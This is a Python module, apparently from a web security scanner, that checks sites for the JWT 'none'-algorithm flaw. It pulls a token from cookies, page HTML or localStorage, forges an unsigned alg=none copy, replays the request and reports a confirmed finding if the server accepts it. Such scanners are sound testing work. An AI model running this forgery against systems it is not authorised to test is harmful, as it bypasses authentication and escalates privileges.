"""JWT none-algorithm check.

Per-page. Looks for a JWT-shaped cookie or Authorization header on
the current page, replaces its signature with the none algorithm,
replays the request, and inspects the response for privilege
upgrade markers.

The evidence is the response body containing the elevated
privilege markers. A screenshot of the browser would not show this
— the replay goes through the request context, not the page.
"""
from __future__ import annotations

import base64
import json
import re
from typing import List, Optional

from playwright.async_api import BrowserContext, Page

from core.enums import EvidenceType, FindingSource
from core.models import Finding

from dast.injectors.vuln_types import get as get_vuln_type

from .base_check import BaseCheck


_JWT_RE = re.compile(
    r"eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]*"
)


def _b64url_decode(s: str) -> Optional[str]:
    try:
        padded = s + "=" * (-len(s) % 4)
        return base64.urlsafe_b64decode(padded).decode("utf-8")
    except Exception:
        return None


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _craft_none_token(jwt: str) -> Optional[str]:
    parts = jwt.split(".")
    if len(parts) != 3:
        return None

    header_json = _b64url_decode(parts[0])
    payload_json = _b64url_decode(parts[1])
    if not header_json or not payload_json:
        return None

    try:
        header = json.loads(header_json)
    except Exception:
        return None

    header["alg"] = "none"
    new_header = _b64url_encode(
        json.dumps(header, separators=(",", ":")).encode()
    )
    return f"{new_header}.{parts[1]}."


class JwtCheck(BaseCheck):
    name = "jwt"

    def __init__(self, config, confirmer):
        super().__init__(config)
        self.confirmer = confirmer

    async def run(
        self, page: Page, context: BrowserContext,
        url: str, target_host: str,
    ) -> List[Finding]:
        out: List[Finding] = []

        token, location = await self._locate_token(page, context, url)
        if not token:
            return out

        forged = _craft_none_token(token)
        if not forged:
            return out

        original_cookies = []
        try:
            if location == "cookie":
                original_cookies = await context.cookies(url)
                cookies = [dict(c) for c in original_cookies]
                for c in cookies:
                    if c["value"] == token:
                        c["value"] = forged
                await context.add_cookies(cookies)
                resp = await context.request.get(url, timeout=8000)
                body = await resp.text()
            else:
                resp = await context.request.get(
                    url,
                    headers={"Authorization": f"Bearer {forged}"},
                    timeout=8000,
                )
                body = await resp.text()
        except Exception:
            return out
        finally:
            # Re-adding the original cookie objects overwrites the forged
            # value. Without this, every later check on the same context
            # inherits a permanently broken session.
            if original_cookies:
                try:
                    await context.add_cookies(original_cookies)
                except Exception:
                    pass

        result = self.confirmer.confirm(
            "jwt_none", forged, body, "", 0, 0,
        )
        if not result.confirmed:
            return out

        vt = get_vuln_type("jwt_none")
        out.append(Finding(
            source=FindingSource.DAST.value,
            rule_id="DAST:JWT_NONE-CONFIRMED",
            category=vt.label,
            url=url,
            severity=vt.default_severity,
            confidence="HIGH",
            confidence_score=result.confidence,
            cwe=[vt.cwe], owasp=[vt.owasp],
            description=result.evidence,
            evidence=(
                f"JWT with alg=none accepted "
                f"({location} token)"
            ),
            evidence_type=EvidenceType.VISUAL.value,
            mitigation=vt.default_mitigation,
            verdict="TRUE_POSITIVE",
            affected_urls=[url],
            poc_screenshot=None,
        ))
        return out

    @staticmethod
    async def _locate_token(
        page: Page, context: BrowserContext, url: str,
    ) -> tuple[Optional[str], str]:
        try:
            cookies = await context.cookies(url)
            for c in cookies:
                if _JWT_RE.match(c.get("value", "")):
                    return c["value"], "cookie"
        except Exception:
            pass

        try:
            html = await page.content()
            m = _JWT_RE.search(html)
            if m:
                return m.group(0), "header"
        except Exception:
            pass

        try:
            ls_token = await page.evaluate(
                """() => {
                    for (const k of Object.keys(localStorage)) {
                        const v = localStorage.getItem(k) || '';
                        if (v.startsWith('eyJ') && v.split('.').length === 3)
                            return v;
                    }
                    return null;
                }"""
            )
            if ls_token:
                return ls_token, "header"
        except Exception:
            pass

        return None, ""